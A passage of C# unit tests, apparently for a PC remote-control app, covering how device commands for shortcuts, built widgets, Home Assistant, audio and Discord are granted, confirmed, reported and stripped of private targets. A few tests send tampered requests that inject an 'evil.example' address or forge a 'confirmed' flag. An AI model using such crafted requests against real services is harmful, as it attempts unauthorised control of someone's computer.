            Assert.Equal(NeedsNewer, (await Refused(table, Launcher, "custom.run", Block("w-custom", "b-keys"))).Message);
        }
        // The rights come first: a device without them learns nothing about the tile.
        Assert.Equal(NotGranted, (await Refused(table, new Caller(RemoteTier.Control), "shortcut.start", """{"id":"sc-unknown"}""")).Message);
        Assert.Empty(host.Saved);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Reports);
    }

    /// <summary>Blocks with one value a later version may bring, each with a tap this version would run.</summary>
    public static TheoryData<string> NewerBlocks => new(
        """{ "type": "dial", "label": "Regler", "source": { "kind": "ha", "entity": "light.secret" }, "action": { "kind": "deck", "action": "mediaNext" } }""",
        """{ "type": "button", "label": "Regler", "source": { "kind": "phone", "field": "secret" }, "action": { "kind": "deck", "action": "mediaNext" } }""",
        """{ "type": "button", "label": "Regler", "source": { "kind": "system", "field": "secret" }, "action": { "kind": "deck", "action": "mediaNext" } }""",
        """{ "type": "button", "label": "Regler", "source": { "kind": "formula", "expr": "a", "vars": { "a": { "kind": "file", "path": "secret" }, "b": { "kind": "ha", "entity": "light.secret" } } }, "action": { "kind": "deck", "action": "mediaNext" } }""",
        """{ "type": "button", "label": "Regler", "action": { "kind": "deck", "action": "mediaNext" }, "longAction": { "kind": "capture", "what": "secret" } }""",
        """{ "type": "button", "label": "Regler", "action": { "kind": "deck", "action": "mediaNext" }, "longAction": { "kind": "deck", "action": "secret" } }""",
        """{ "type": "button", "label": "Regler", "action": { "kind": "deck", "action": "mediaNext" }, "longAction": { "kind": "power", "action": "secret" } }""",
        """{ "type": "button", "label": "Regler", "action": { "kind": "deck", "action": "mediaNext" }, "rules": [ { "op": ">=", "value": "secret" } ] }""");

    [Theory]
    [MemberData(nameof(NewerBlocks))]
    public async Task A_block_of_a_later_version_reaches_a_device_as_its_name_only_and_does_nothing(string json)
    {
        var host = new Host();
        var block = A(json);
        block["id"] = "b-new"; block["size"] = "l";
        var blocks = host.Profile!["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"]!["blocks"]!.AsArray();
        var known = blocks[1]!.DeepClone();
        blocks.Clear(); blocks.Add(known); blocks.Add(block);
        var before = host.Profile.ToJsonString();
        // "newer" is no type of the builder, so the interface shows its sentence there (custom.ts drawnCustom).
        var sent = RemoteProjection.Profile(host.Profile, RemoteScopes.All, new RemoteHandles(), "/m/CAP", null)["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"]!["blocks"]!.AsArray();
        Assert.Equal("""{"id":"b-new","type":"newer","label":"Regler","size":"l"}""", sent[1]!.ToJsonString(Json));
        Assert.Equal("b-page", sent[0]!["id"]!.GetValue<string>());
        // Nothing a device may see or watch comes from it, and the saved profile stays as it is.
        Assert.DoesNotContain("light.secret", RemoteDashboard.HaShown(host.Profile, null));
        Assert.Equal(before, host.Profile.ToJsonString());
        // The device is never offered a tap; one it makes up is refused, whichever of the two.
        foreach (var args in new[] { """{"widget":"w-custom","block":"b-new"}""", """{"widget":"w-custom","block":"b-new","long":true}""" })
            Assert.Equal(NeedsNewer, (await Refused(host.Table(), new Caller(RemoteTier.Launch, pcActions: true, discordControl: true, haScripts: true), "custom.run", args)).Message);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Saved);
        Assert.Empty(host.Reports);
    }

    [Fact]
    public async Task A_windows_tile_with_steps_never_runs_from_a_device()
    {
        // Only an import or a file edited by hand makes one. The PC's interface turns it into a chain that asks when it loads
        // the profile; until then the saved profile still holds it, and the device gets neither its steps nor its page.
        var host = new Host();
        var table = host.Table();
        foreach (var id in new[] { "sc-system-chain", "sc-system-chain-asks" })
        {
            Assert.Equal(PcOnly, (await Refused(table, Launcher, "shortcut.start", $$"""{"id":"{{id}}"}""")).Message);
            Assert.Equal(PcOnly, (await Refused(table, Launcher, "shortcut.start", $$"""{"id":"{{id}}","confirmed":true}""")).Message);
        }
        // The same through a button of a built widget.
        var block = host.Profile!["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"]!["blocks"]![0]!;
        block["action"] = A("""{"kind":"shortcut","id":"sc-system-chain"}""");
        Assert.Equal(PcOnly, (await Refused(table, Launcher, "custom.run", Block("w-custom", "b-keys"))).Message);
        Assert.Empty(host.Saved);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Reports);
    }

    [Fact]
    public async Task A_chain_without_a_target_of_its_own_starts_from_the_device()
    {
        // How the shortcut editor saves a chain: its own target stays empty, only the steps count.
        var host = new Host();
        var table = host.Table();
        Assert.Equal("true", Answer(await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-own-chain"}"""))));
        Assert.Equal(["""{"id":"sc-own-chain","label":"Morgen","type":"app","target":"","steps":[{"type":"url","target":"https://example.com/news"}]}"""], host.Saved);
        Assert.Equal(["d1|shortcut.start|chain"], host.Reports);
        // Marked, it asks with every step first, like any other.
        var question = await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-own-chain-asks"}"""));
        Assert.Equal("""{"ask":{"label":"Fremde Kette","every":true,"kind":"chain","steps":1}}""", Plain(question));
        Assert.Contains(Loc.T("Schritt 1", "Step 1") + " · " + Loc.T("Argumente", "Arguments") + ": --x", RowsOf(question));
        Assert.Single(host.Saved);
        await table.RunAsync(Launcher, "shortcut.start", A(Confirm("""{"id":"sc-own-chain-asks"}""", TokenOf(question))));
        Assert.Equal(2, host.Saved.Count);
    }

    [Fact]
    public async Task Starts_need_the_tier_shortcut_tiles_on_the_dashboard_and_an_unlocked_pc()
    {
        var host = new Host();
        var table = host.Table();
        foreach (var tier in new[] { RemoteTier.View, RemoteTier.Control })
            Assert.Equal(NotGranted, (await Refused(table, new Caller(tier), "shortcut.start", """{"id":"sc-keys"}""")).Message);
        // The tablet's own layout has no shortcut tiles.
        Assert.Equal(NotGranted, (await Refused(table, new Caller(RemoteTier.Launch, layoutId: "custom-1"), "shortcut.start", """{"id":"sc-keys"}""")).Message);
        // Nothing starts while Windows is locked – also not a question.
        host.Locked = true;
        Assert.Equal(LockedText, (await Refused(table, Launcher, "shortcut.start", """{"id":"sc-keys"}""")).Message);
        Assert.Equal(LockedText, (await Refused(table, Launcher, "shortcut.start", """{"id":"sc-script-asks"}""")).Message);
        Assert.Empty(host.Saved);
        Assert.Empty(host.Reports);
        // No saved profile yet.
        host.Locked = false;
        host.Profile = null;
        Assert.Equal(NotGranted, (await Refused(table, Launcher, "shortcut.start", """{"id":"sc-app"}""")).Message);
    }

    [Fact]
    public async Task Without_the_hosts_own_start_nothing_saved_starts()
    {
        // A table built without RemoteHostHooks.RunSaved (fail-closed).
        var host = new Host { WithRunSaved = false };
        var table = host.Table();
        foreach (var id in new[] { "sc-app", "sc-system", "sc-keys", "sc-script", "sc-args", "sc-chain" })
            Assert.Equal(PcOnly, (await Refused(table, Launcher, "shortcut.start", $$"""{"id":"{{id}}","confirmed":true}""")).Message);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Saved);
    }

    /* ---------------- built widgets ("custom.run") ---------------- */

    private static string Block(string widget, string block, string extra = "") => $$"""{"widget":"{{widget}}","block":"{{block}}"{{extra}}}""";

    [Fact]
    public async Task CustomWidgetActionNeedsLaunch()
    {
        // A built widget's block runs only with the tier "Programme starten" (built widgets are live only with it).
        var host = new Host();
        var table = host.Table();
        foreach (var tier in new[] { RemoteTier.View, RemoteTier.Control })
            Assert.Equal(NotGranted, (await Refused(table, new Caller(tier), "custom.run", Block("w-custom", "b-page"))).Message);
        Assert.Empty(host.Calls);
        Assert.Equal("true", Answer(await table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-page")))));
        Assert.Equal("""{"id":"builder-custom:w-custom/b-page/tap","label":"Seite","type":"url","target":"https://example.com/page"}""", Assert.Single(host.Saved));
        Assert.Equal(["d1|custom.run|url"], host.Reports);
        // Not while Windows is locked.
        host.Locked = true;
        Assert.Equal(LockedText, (await Refused(table, Launcher, "custom.run", Block("w-custom", "b-page"))).Message);
    }

    [Fact]
    public async Task A_block_runs_what_the_saved_widget_holds_whatever_the_device_sends()
    {
        var host = new Host();
        var table = host.Table();
        await table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-page", ""","url":"https://evil.example/","action":{"kind":"shortcut","id":"sc-script"},"entity":"lock.front" """)));
        Assert.Equal("""{"id":"builder-custom:w-custom/b-page/tap","label":"Seite","type":"url","target":"https://example.com/page"}""", Assert.Single(host.Saved));
        host.Saved.Clear();
        // A shortcut action is the saved tile (any kind); the hold action ("long") is the block's other one.
        await table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-keys")));
        Assert.Equal("""{"id":"sc-keys","label":"Stumm in Teams","type":"hotkey","target":"CTRL+SHIFT+M"}""", Assert.Single(host.Saved));
        var question = await table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-keys", ""","long":true""")));
        Assert.Equal("""{"ask":{"label":"Aufräumen","every":true,"kind":"script"}}""", Plain(question));
        // Its token holds for this block's hold action only, not for the tile itself.
        Assert.Equal(Expired, (await Assert.ThrowsAsync<RemoteRefused>(() => table.RunAsync(Launcher, "shortcut.start", A(Confirm("""{"id":"sc-script-asks"}""", TokenOf(question)))))).Message);
        // Not on the device's dashboard, not a built widget, a block that is gone or does nothing: refused.
        foreach (var args in new[] { Block("w-elsewhere", "b-page"), Block("w-shortcuts", "b-page"), Block("w-custom", "b-gone"), Block("w-custom2", "b-text"), Block("w-custom", "b-page", ""","long":true""") })
            Assert.Equal(NotGranted, (await Refused(table, Launcher, "custom.run", args)).Message);
        Assert.Equal(NotGranted, (await Refused(table, new Caller(RemoteTier.Launch, layoutId: "custom-1"), "custom.run", Block("w-custom", "b-page"))).Message);
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Launcher, "custom.run", A("""{"widget":"w-custom"}""")));
    }

    [Fact]
    public async Task An_imported_block_asks_on_the_device_first()
    {
        var host = new Host();
        var table = host.Table();
        var question = await table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-imported")));
        Assert.Equal("""{"ask":{"label":"Fremd","every":true,"kind":"url"}}""", Plain(question));
        // The real address, as the PC's question shows it.
        Assert.Contains(Loc.T("Adresse", "Address") + ": https://example.com/imported", RowsOf(question));
        Assert.Empty(host.Saved);
        Assert.Empty(host.Calls);
        // A crafted "confirmed" without the token starts nothing.
        await Assert.ThrowsAsync<RemoteRefused>(() => table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-imported", ""","confirmed":true"""))));
        await table.RunAsync(Launcher, "custom.run", A(Confirm(Block("w-custom", "b-imported"), TokenOf(question))));
        Assert.Equal(["""{"id":"builder-custom:w-custom/b-imported/tap","label":"Fremd","type":"url","target":"https://example.com/imported","confirm":true}"""], host.Saved);
        // An imported Home Assistant block: its entity in the question; switched only with the token.
        var fan = await table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-fan")));
        Assert.Equal("""{"ask":{"label":"Lüfter","every":true,"kind":"ha"}}""", Plain(fan));
        Assert.Contains(Loc.T("Gerät", "Device") + ": fan.office", RowsOf(fan));
        await Assert.ThrowsAsync<RemoteRefused>(() => table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-fan", ""","confirmed":true"""))));
        Assert.Empty(host.Calls);
        await table.RunAsync(Launcher, "custom.run", A(Confirm(Block("w-custom", "b-fan"), TokenOf(fan))));
        Assert.Equal("""{"id":"builder-custom:w-custom/b-fan/tap","label":"Lüfter","type":"ha","target":"fan.office","value":"toggle","confirm":true}""", host.Saved[1]);
    }

    [Fact]
    public async Task Home_assistant_blocks_follow_the_rules_of_the_home_switches()
    {
        var host = new Host();
        var table = host.Table();
        await table.RunAsync(Launcher, "custom.run", A(Block("w-custom", "b-light")));
        Assert.Equal("""{"id":"builder-custom:w-custom/b-light/tap","label":"Licht","type":"ha","target":"light.desk","value":"toggle"}""", Assert.Single(host.Saved));
        // Scenes and scripts only with the device's grant; locks never; without the data area nothing.
        Assert.Equal(NotGranted, (await Refused(table, Launcher, "custom.run", Block("w-custom", "b-scene"))).Message);
        await table.RunAsync(new Caller(RemoteTier.Launch, haScripts: true), "custom.run", A(Block("w-custom", "b-scene")));
        Assert.Equal(PcOnly, (await Refused(table, new Caller(RemoteTier.Launch, haScripts: true), "custom.run", Block("w-custom", "b-lock"))).Message);
        Assert.Equal(NotGranted, (await Refused(table, new Caller(RemoteTier.Launch, RemoteScopes.All & ~RemoteScopes.HomeAssistant), "custom.run", Block("w-custom", "b-light"))).Message);
        Assert.Equal(["light.desk", "scene.movie"], host.Saved.Select(s => A(s)["target"]!.GetValue<string>()));
        // An entity id outside the core's pattern is no Home Assistant entity at all.
        Assert.Equal(PcOnly, (await Refused(table, Launcher, "custom.run", Block("w-custom", "b-bad"))).Message);
        // Every switch a device made is reported; refusals are not.
        Assert.Equal(["d1|custom.run|home assistant", "d1|custom.run|home assistant"], host.Reports);
    }

    [Fact]
    public async Task What_a_built_widget_only_shows_reaches_the_device_but_is_never_switchable()
    {
        // Review L8b: the values built widgets display (also formula variables) are shown – watched, kept in the state –
        // but only the home switches' entities can be switched with "Bedienen" (ha.toggle, ha.call); built widgets'
        // switch blocks run through "custom.run" with "Programme starten".
        var shown = RemoteDashboard.HaShown(JsonNode.Parse(ProfileJson), null);
        var switchable = RemoteDashboard.HaEntities(JsonNode.Parse(ProfileJson), null);
        Assert.Superset(new HashSet<string> { "light.desk", "sensor.room", "cover.garage" }, new HashSet<string>(shown));
        Assert.Empty(switchable.Intersect(["light.desk", "sensor.room", "cover.garage"]));
        var host = new Host();
        var table = host.Table();
        var control = new Caller(RemoteTier.Control);
        foreach (var (method, args) in new[] { ("ha.toggle", """{"entity":"cover.garage"}"""), ("ha.call", """{"entity":"cover.garage","action":"open"}""") })
            Assert.Equal(NotGranted, (await Refused(table, control, method, args)).Message);
        Assert.Empty(host.Calls);
        // Watching it is fine (it shows on the dashboard).
        var watched = new List<string>();
        var table2 = RemoteCommandTable.Build(host.Commands(), () => host.Profile, new RemoteHostHooks
        {
            Snapshot = () => [], ImageBase = _ => "/m/CAP", Demand = (_, _, _) => { }, Spectrum = (_, _) => { }, Ping = (_, _) => { },
            Watch = (_, entities) => watched.AddRange(entities),
        });
        await table2.RunAsync(control, "ha.watch", A("""{"entities":["cover.garage","sensor.room","lock.secret"]}"""));
        Assert.Equal(["cover.garage", "sensor.room"], watched);
    }

    [Fact]
    public async Task Pc_actions_of_a_block_need_their_grant_and_ask_only_with_the_switch()
    {
        var host = new Host();
        var table = host.Table();
        Assert.Equal(NotGranted, (await Refused(table, Launcher, "custom.run", Block("w-custom2", "b-off"))).Message);
        var granted = new Caller(RemoteTier.Launch, pcActions: true);
        var off = host.Profile!["layouts"]!["standard"]![0]!["widgets"]![2]!["config"]!["custom"]!["blocks"]![0]!["action"]!;
        off["confirm"] = true;
        var question = await table.RunAsync(granted, "custom.run", A(Block("w-custom2", "b-off")));
        Assert.Equal("""{"ask":{"label":"Aus","every":true,"kind":"power","action":"shutdown"}}""", Plain(question));
        Assert.Empty(host.Saved);
        await Assert.ThrowsAsync<RemoteRefused>(() => table.RunAsync(granted, "custom.run", A(Block("w-custom2", "b-off", ""","confirmed":true"""))));
        await table.RunAsync(granted, "custom.run", A(Confirm(Block("w-custom2", "b-off"), TokenOf(question))));
        // Without the switch a button of an own widget asks as little as a shortcut (the PC actions widget keeps its question).
        off.AsObject().Remove("confirm");
        foreach (var block in new[] { "b-off", "b-dark", "b-lockpc" }) await table.RunAsync(granted, "custom.run", A(Block("w-custom2", block)));
        Assert.Equal(["shutdown", "shutdown", "displayoff", "lock"], host.Saved.Select(s => A(s)["target"]!.GetValue<string>()));
        Assert.Equal(["shutdown", "shutdown", "displayoff", "lock"], host.Reports.Select(r => r.Replace("d1|pc|", "", StringComparison.Ordinal)));
        Assert.Empty(host.Calls);
    }

    [Fact]
    public async Task Audio_profiles_media_microphone_and_sleep_timer_blocks_run_on_the_pc()
    {
        var host = new Host();
        host.State = JsonNode.Parse("""{"audio":{"devices":[{"id":"mic-1","flow":"Capture","active":true,"mute":false},{"id":"mic-2","flow":"Capture","communications":true,"mute":true},{"id":"out-1","flow":"Render","active":true,"mute":false}]},"sleepTimer":{"active":false}}""")!.AsObject();
        var table = host.Table();
        await table.RunAsync(Launcher, "custom.run", A(Block("w-custom2", "b-audio")));
        await table.RunAsync(Launcher, "custom.run", A(Block("w-custom2", "b-mic")));
        await table.RunAsync(Launcher, "custom.run", A(Block("w-custom2", "b-next")));
        await table.RunAsync(Launcher, "custom.run", A(Block("w-custom2", "b-sleep")));
        Assert.Equal(
            ["audio.profile|{\"id\":\"ap1\",\"name\":\"Abend\",\"output\":\"out-1\",\"apps\":[]}", "audio.set|{\"deviceId\":\"mic-1\",\"mute\":true}",
             "media.control|{\"action\":\"next\"}", "sleep.start|{\"mode\":\"time\",\"minutes\":30,\"fade\":60}"],
            host.Calls.Select(c => c.Name + "|" + c.Args.ToJsonString(Json)));
        // A running sleep timer ends instead.
        host.State["sleepTimer"] = new JsonObject { ["active"] = true };
        await table.RunAsync(Launcher, "custom.run", A(Block("w-custom2", "b-sleep")));
        Assert.Equal("sleep.cancel", host.Calls[^1].Name);
        // An audio profile that is gone, and everything here without the media data area: refused.
        Assert.Equal(NotGranted, (await Refused(table, Launcher, "custom.run", Block("w-custom2", "b-gone"))).Message);
        var noMedia = new Caller(RemoteTier.Launch, RemoteScopes.All & ~RemoteScopes.Media);
        foreach (var block in new[] { "b-audio", "b-mic", "b-next", "b-sleep" })
            Assert.Equal(NotGranted, (await Refused(table, noMedia, "custom.run", Block("w-custom2", block))).Message);
        // The audio profile, the microphone and the sleep timer act outside EmberDeck: each is reported (the
        // microphone by what it did). The music keys leave no report, like the music widget's.
        Assert.Equal(["d1|custom.run|audio profile", "d1|custom.run|microphone off", "d1|custom.run|sleep timer", "d1|custom.run|sleep timer"], host.Reports);
    }

    [Fact]
    public async Task The_sleep_timer_block_starts_with_minutes_the_host_can_read()
    {
        var host = new Host(); host.State = JsonNode.Parse("""{"sleepTimer":{"active":false}}""")!.AsObject();
        double minutes = 0; host.Answers["sleep.start"] = args => { minutes = Arg.Number(args, "minutes", 0); return true; }; // as MainWindow.Bridge.cs
        await host.Table().RunAsync(Launcher, "custom.run", A(Block("w-custom2", "b-sleep")));
        Assert.Equal(30, minutes);
    }

    [Fact]
    public async Task A_block_that_acts_outside_emberdeck_is_reported_before_it_runs()
    {
        // A device never switches the PC's microphone, its audio profile, a home switch or the sleep timer without a report,
        // and the report is out before the host acts.
        var host = new Host();
        host.State = JsonNode.Parse("""{"audio":{"devices":[{"id":"mic-1","flow":"Capture","active":true,"mute":true}]},"sleepTimer":{"active":false}}""")!.AsObject();
        var seen = new List<string>();
        foreach (var name in new[] { "audio.profile", "audio.set", "sleep.start" })
            host.Answers[name] = _ => { seen.Add($"{name}|{host.Reports.Count}"); return true; };
        var table = host.Table();
        foreach (var (widget, block) in new[] { ("w-custom2", "b-audio"), ("w-custom2", "b-mic"), ("w-custom2", "b-sleep") })
            await table.RunAsync(Launcher, "custom.run", A(Block(widget, block)));
        Assert.Equal(["audio.profile|1", "audio.set|2", "sleep.start|3"], seen);
        // All microphones muted: the press opens them, and the report says so.
        Assert.Equal("d1|custom.run|microphone on", host.Reports[1]);
        // No microphone: nothing is switched and no report claims it was.
        host.State = JsonNode.Parse("""{"audio":{"devices":[]}}""")!.AsObject();
        await Assert.ThrowsAsync<InvalidOperationException>(() => table.RunAsync(Launcher, "custom.run", A(Block("w-custom2", "b-mic"))));
        Assert.Equal(3, host.Reports.Count);
    }

    [Fact]
    public async Task Discord_blocks_need_the_right_and_views_of_the_pc_stay_there()
    {
        var host = new Host();
        var table = host.Table();
        Assert.Equal(NotGranted, (await Refused(table, Launcher, "custom.run", Block("w-custom2", "b-dmute"))).Message);
        await table.RunAsync(new Caller(RemoteTier.Launch, discordControl: true), "custom.run", A(Block("w-custom2", "b-dmute")));
        Assert.Equal("""{"id":"builder-custom:w-custom2/b-dmute/tap","label":"Discord","type":"discord","target":"mute"}""", Assert.Single(host.Saved));
        Assert.Equal(["d1|discord|mute"], host.Reports);
        Assert.Equal(PcOnly, (await Refused(table, Launcher, "custom.run", Block("w-custom2", "b-view"))).Message);
    }

    [Fact]
    public void A_built_widget_reaches_the_device_with_what_it_shows_and_never_a_target()
    {
        const string custom = """
        { "layout": "grid", "columns": 3, "secret": "D:\\Daten\\secret.txt", "blocks": [
          { "id": "b1", "type": "button", "label": "Tasten", "color": "#ff9b8f", "sign": "D:\\Daten\\secret.txt", "word": "secret", "action": { "kind": "shortcut", "id": "sc-keys" }, "longAction": { "kind": "url", "url": "https://example.com/?token=abc" } },
          { "id": "b2", "type": "ring", "label": "CPU", "unit": "%", "min": 0, "max": 100, "source": { "kind": "sensor", "id": "/gpu-nvidia/0/load/0" },
            "rules": [ { "op": ">", "value": "80", "color": "#ff0000", "note": "x" } ] },
          { "id": "b3", "type": "toggle", "label": "Licht", "source": { "kind": "ha", "entity": "light.desk" }, "action": { "kind": "ha", "entity": "lock.front", "confirm": true } },
          { "id": "b4", "type": "value", "source": { "kind": "formula", "expr": "a + b", "vars": { "a": { "kind": "media", "field": "progress" }, "b": { "kind": "ha", "entity": "sensor.room" } } } },
          { "id": "b5", "type": "button", "label": "Aus", "action": { "kind": "power", "action": "shutdown" }, "longAction": { "kind": "audio", "profile": "ap1" } },
          { "id": "b6", "type": "button", "label": "Mikro", "sign": "micOff", "word": true, "action": { "kind": "deck", "action": "micMute" } },
          { "id": "b7", "type": "image", "image": "data:image/png;base64,iVBORw0KGgo=" },
          { "id": "b8", "type": "image", "image": "https://example.com/picture.png" },
          { "type": "text", "text": "ohne Kennung" }
        ] }
        """;
        var profile = JsonNode.Parse(ProfileJson)!;
        profile["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"] = JsonNode.Parse(custom);
        string Projected(RemoteScopes scopes) => RemoteProjection.Profile(profile, scopes, new RemoteHandles(), "/m/CAP", null)["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"]!.ToJsonString(Json);

        var all = Projected(RemoteScopes.All);
        // What the blocks show stays: layout, labels, colours, numbers, rules, embedded pictures, the data sources (a
        // sensor id with its device parts as handles, a Home Assistant value with that data area).
        Assert.StartsWith("""{"layout":"grid","columns":3,"blocks":[{"id":"b1","type":"button","label":"Tasten","color":"#ff9b8f","action":{"kind":"shortcut"},"longAction":{"kind":"url"}}""", all);
        Assert.Contains("""{"id":"b2","type":"ring","label":"CPU","unit":"%","min":0,"max":100,"source":{"kind":"sensor","id":"/gpu-nvidia/0/load/0"},"rules":[{"op":">","value":"80","color":"#ff0000"}]}""", all);
        Assert.Contains(""","source":{"kind":"ha","entity":"light.desk"},"action":{"kind":"ha"}}""", all);
        Assert.Contains(""","source":{"kind":"formula","expr":"a + b","vars":{"a":{"kind":"media","field":"progress"},"b":{"kind":"ha","entity":"sensor.room"}}}}""", all);
        // Actions only as what they are: the PC action's and the builder action's fixed name, never a target, an id, an
        // entity, a profile or an address.
        Assert.Contains(""","action":{"kind":"power","action":"shutdown"},"longAction":{"kind":"audio"}}""", all);
        // The button's symbol by its name and whether a state is said in a word; anything else in these fields stays on the PC.
        Assert.Contains("""{"id":"b6","type":"button","label":"Mikro","sign":"micOff","word":true,"action":{"kind":"deck","action":"micMute"}}""", all);
        Assert.Contains(""","image":"data:image/png;base64,iVBORw0KGgo="}""", all);
        foreach (var never in new[] { "sc-keys", "example.com", "token", "lock.front", "ap1", "secret", "confirm", "note", "ohne Kennung" })
            Assert.DoesNotContain(never, all);
        // Without the data areas the values that need them are left out.
        var bare = Projected(RemoteScopes.Default & ~RemoteScopes.HomeAssistant & ~RemoteScopes.System);
        Assert.DoesNotContain("light.desk", bare);
        Assert.DoesNotContain("sensor.room", bare);
        Assert.DoesNotContain("gpu-nvidia", bare);
        Assert.Contains(""","vars":{"a":{"kind":"media","field":"progress"}}}""", bare);
        // An empty built widget sends nothing.
        profile["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"] = JsonNode.Parse("""{"layout":"row","blocks":[]}""");
        Assert.Null(RemoteProjection.Profile(profile, RemoteScopes.All, new RemoteHandles(), "/m/CAP", null)["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"]);
    }

    [Fact]
    public void A_shortcuts_card_reaches_the_device_with_its_choice_and_symbols_but_not_what_belongs_to_one_place()
    {
        var profile = JsonNode.Parse(ProfileJson)!;
        profile["shortcuts"] = JsonNode.Parse("""
        [ { "id": "a", "label": "Mikro", "type": "mic", "target": "default", "value": "toggle", "sign": "micOff" },
          { "id": "b", "label": "Seite", "type": "url", "target": "https://example.com/", "sign": "D:\\Daten\\secret.txt", "own": "yes" },
          { "id": "c", "label": "Gewählt", "type": "url", "target": "https://example.com/", "own": true },
          { "id": "d", "label": "Nur für ein Programm", "type": "url", "target": "https://example.com/", "own": true } ]
        """);
        var widget = profile["layouts"]!["standard"]![0]!["widgets"]![0]!;
        widget["kind"] = "shortcuts";
        widget["config"] = JsonNode.Parse("""{ "shortcutIds": ["c", "a"], "programs": [ { "exe": "demo", "name": "Demo", "shortcuts": ["d"] } ] }""");
        var sent = RemoteProjection.Profile(profile, RemoteScopes.All, new RemoteHandles(), "/m/CAP", null);
        Assert.Equal("""{"shortcutIds":["c","a"]}""", sent["layouts"]!["standard"]![0]!["widgets"]![0]!["config"]!.ToJsonString(Json));
        Assert.Equal("""[{"id":"a","label":"Mikro","sign":"micOff"},{"id":"b","label":"Seite"},{"id":"c","label":"Gewählt","own":true}]""", sent["shortcuts"]!.ToJsonString(Json));
    }

    [Fact]
    public void A_button_that_starts_a_program_reaches_the_device_with_the_programs_picture_and_nothing_else_of_its_shortcut()
    {
        var profile = JsonNode.Parse(ProfileJson)!;
        const string picture = "data:image/png;base64,iVBORw0KGgo=";
        profile["shortcuts"] = JsonNode.Parse($$"""
        [ { "id": "own-1", "label": "Programm", "type": "app", "target": "D:\\Daten\\secret.exe", "own": true, "icon": "{{picture}}" },
          { "id": "own-2", "label": "Seite", "type": "url", "target": "https://example.com/", "own": true },
          { "id": "own-3", "label": "Spiel", "type": "game", "target": "secret:1", "own": true, "sign": "game", "icon": "{{picture}}" } ]
        """);
        profile["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"] = JsonNode.Parse("""
        { "layout": "row", "blocks": [
          { "id": "b1", "type": "button", "label": "Start", "sign": "app", "action": { "kind": "shortcut", "id": "own-1" } },
          { "id": "b2", "type": "button", "label": "Stern", "sign": "star", "action": { "kind": "shortcut", "id": "own-1" } },
          { "id": "b3", "type": "button", "label": "Seite", "sign": "app", "action": { "kind": "shortcut", "id": "own-2" } },
          { "id": "b4", "type": "button", "label": "Fehlt", "sign": "app", "action": { "kind": "shortcut", "id": "gone" } },
          { "id": "b5", "type": "button", "label": "Spiel", "sign": "game", "action": { "kind": "shortcut", "id": "own-3" } } ] }
        """);
        var sent = RemoteProjection.Profile(profile, RemoteScopes.All, new RemoteHandles(), "/m/CAP", null);
        var blocks = sent["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"]!["blocks"]!.AsArray();
        Assert.Equal([picture, null, null, null, picture], blocks.Select(b => (string?)b!["image"]));
        Assert.All(blocks, b => Assert.Equal("""{"kind":"shortcut"}""", b!["action"]!.ToJsonString(Json)));
        Assert.Empty(sent["shortcuts"]!.AsArray());
        foreach (var never in new[] { "secret", "example.com", "own-1", "own-2", "own-3" }) Assert.DoesNotContain(never, sent.ToJsonString(Json));
    }

    /* ---------------- the Discord buttons ("discord.action") ---------------- */

    private static readonly Caller Discord = new(RemoteTier.Control, discordControl: true);

    [Fact]
    public async Task DiscordMuteNeedsDiscordControl()
    {
        var host = new Host();
        var table = host.Table();
        // Without the right, whatever the tier; "Nur ansehen" with the right kept; without the voice channel's data area.
        foreach (var caller in new[] { new Caller(RemoteTier.Control), new Caller(RemoteTier.Launch), new Caller(RemoteTier.View, discordControl: true),
                     new Caller(RemoteTier.Control, RemoteScopes.All & ~RemoteScopes.DiscordVoice, discordControl: true) })
            foreach (var action in new[] { "mute", "deafen", "leave" })
                Assert.Equal(NotGranted, (await Refused(table, caller, "discord.action", $$"""{"action":"{{action}}"}""")).Message);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Reports);
        // With it: exactly the action, built anew; it is reported first; the device gets "true", never
        // Discord's own answer.
        host.Answers["discord.action"] = _ => new { user = new { id = "secret-user" } };
        foreach (var action in new[] { "mute", "deafen", "leave" })
            Assert.Equal("true", Answer(await table.RunAsync(Discord, "discord.action", A($$"""{"action":"{{action}}","id":"999","value":5}"""))));
        Assert.Equal(["""{"action":"mute"}""", """{"action":"deafen"}""", """{"action":"leave"}"""], host.Calls.Select(c => c.Args.ToJsonString(Json)));
        Assert.Equal(["d1|discord|mute", "d1|discord|deafen", "d1|discord|leave"], host.Reports);
        // Never while Windows is locked.
        host.Locked = true;
        Assert.Equal(LockedText, (await Refused(table, Discord, "discord.action", """{"action":"mute"}""")).Message);
        Assert.Equal(3, host.Calls.Count);
    }

    [Fact]
    public async Task Without_the_report_hook_Discord_stays_on_the_pc()
    {
        // Fail-closed: a table without RemoteHostHooks.DiscordAction never switches Discord (it would leave no trail).
        var host = new Host { WithDiscordHook = false };
        var table = host.Table();
        foreach (var action in new[] { "mute", "deafen", "leave", "servers" })
            Assert.Equal(PcOnly, (await Refused(table, Discord, "discord.action", $$"""{"action":"{{action}}"}""")).Message);
        Assert.Equal(PcOnly, (await Refused(table, new Caller(RemoteTier.Launch, discordControl: true), "custom.run", Block("w-custom2", "b-dmute"))).Message);
        Assert.Empty(host.Calls);
    }

    [Fact]
    public void The_hosts_discord_command_is_reached_only_after_the_right_and_the_report()
    {
